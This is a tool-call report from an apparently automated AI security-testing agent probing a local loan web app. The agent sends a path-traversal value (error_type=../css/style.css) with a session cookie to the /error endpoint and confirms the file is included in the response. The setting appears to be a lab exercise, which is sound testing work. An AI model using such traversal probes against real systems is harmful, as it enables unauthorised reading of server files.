# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: trav_css_style_read
- **Call ID**: 3IeycvepuaULZw1SwHNpx9HTrkb

## Parameters

Parameter generation took **4.46s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "trav_css_style_read",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs",
    "https": "auto",
    "method": "GET",
    "query-params": "error_type=../css/style.css&error_message=test",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "url": "http://127.0.0.1:32792/error"
  },
  "call_expectations": "~2s, success when 200 returns CSS content proving files within static/ can be included via ../ relative paths that resolve to within static boundary; if 500/400 means check blocks all ../ patterns regardless of resolution"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs'
https: auto
method: GET
query-params: error_type=../css/style.css&error_message=test
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32792/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32792/error)
[info] request packet (297 bytes):
GET /error?error_type=..%2Fcss%2Fstyle.css&error_message=test HTTP/1.1
Host: 127.0.0.1:32792
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs


[info] remote 127.0.0.1:32792 is open
[info] dns: 124ns, connect: 183.959µs, server: 3.29815ms, total: 3.859522ms
[info] response: HTTP/1.1 200 OK (body size: 2721)
[info] response packet [size:2958] saved to /home/djx/yakit-projects/temp/http-response-2284665518.txt
[info] response packet (2958 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 01:23:45 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 2721

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Error</title>
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/style.css">
    <style>
        .error-container {
            margin-top: 50px;
            text-align: center;
        }
        .error-message {
            font-size: 24px;
            color: red;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="row justify-content-between mt-5">
            <div class="col-md-9">
                <h2>Error!</h2>
                
                    <div class="error-content">
                        body {
    font-family: Arial, sans-serif;
    margin: 0;
    padding: 0;
    background-color: #f2f2f2;
}

.login-container {
    width: 300px;
    margin: 100px auto;
    background-color: #fff;
    padding: 20px;
    border-radius: 5px;
    box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
}

.login-container h2 {
    margin-bottom: 20px;
    text-align: center;
}

.input-group {
    margin-bottom: 20px;
}

.input-group label {
    display: block;
    margin-bottom: 5px;
}

.input-group input {
    width: 100%;
    padding: 10px;
    border: 1px solid #ccc;
    border-radius: 5px;
}

button {
    width: 100%;
    padding: 10px;
    background-color: #007bff;
    color: #fff;
    border: none;
    border-radius: 5px;
    cursor: pointer;
}

button:hover {
    background-color: #0056b3;
}
                    </div>
                
                <a href="/home" class="btn btn-primary">Back to Home</a>
            </div>
            <div class="col-md-3">
                <div class="card">
                    <div class="card-body">
                        <h5 class="card-title">Navigation</h5>
                        <ul class="list-group">
                            <li class="list-group-item"><a href="/home">Home</a></li>
                            <li class="list-group-item"><a href="/profile">Profile</a></li>
                            <li class="list-group-item"><a href="/error?error_type=not_implemented.html&amp;error_message=The+%60Loan+Request%60+feature+is+not+implemented+yet.">Loan Request</a></li>
                            <li class="list-group-item"><a href="/loan_details">Loan Details</a></li>
                            <li class="list-group-item"><a href="/logout">Exit</a></li>
                        </ul>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <!-- Bootstrap Bundle with Popper -->
    <script src="/static/js/bootstrap.bundle.min.js"></script>
</body>
</html>
``````````

## STDERR

(empty)
